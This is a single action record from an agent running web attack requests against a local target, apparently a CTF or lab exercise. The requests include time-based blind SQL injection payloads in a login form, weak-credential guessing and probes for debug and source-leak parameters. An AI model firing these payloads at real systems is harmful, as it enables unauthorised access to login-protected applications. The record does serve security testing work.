# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"time_sqli_user","params":{"form":{"password":"x","username":"admin' AND SLEEP(3)-- -"},"max-body-size":400,"method":"POST","timeout":15,"url":"http://127.0.0.1:32999/index.php"},"reason":"时间盲注验证 username 是否拼接到 SQL","tool_name":"do_http_request"},{"identifier":"time_sqli_pass","params":{"form":{"password":"' AND SLEEP(3)-- -","username":"admin"},"max-body-size":400,"method":"POST","timeout":15,"url":"http://127.0.0.1:32999/index.php"},"reason":"时间盲注验证 password 字段","tool_name":"do_http_request"},{"identifier":"weak_creds","params":{"concurrent":3,"form":{"password":"{{params(p)}}","username":"{{params(u)}}"},"fuzztag":true,"max-body-size":400,"max-requests":12,"method":"POST","timeout":10,"url":"http://127.0.0.1:32999/index.php","variables":{"p":["admin","password","simpson","123456","springfield"],"u":["admin","homer","bart","lisa"]}},"reason":"常见弱口令组合测试","tool_name":"do_http_request"},{"identifier":"debug_params","params":{"fuzztag":true,"include-code":"200","max-body-size":300,"max-requests":12,"timeout":8,"url":"http://127.0.0.1:32999/index.php?{{params(q)}}","variables":{"q":["source=1","debug=1","debug=true","show_source=1","test=1","admin=1","page=admin","view=source","src=1","file=index.php"]}},"reason":"探测源码泄露/调试参数","tool_name":"do_http_request"}],"identifier":"time_based_and_weak_creds"}
```

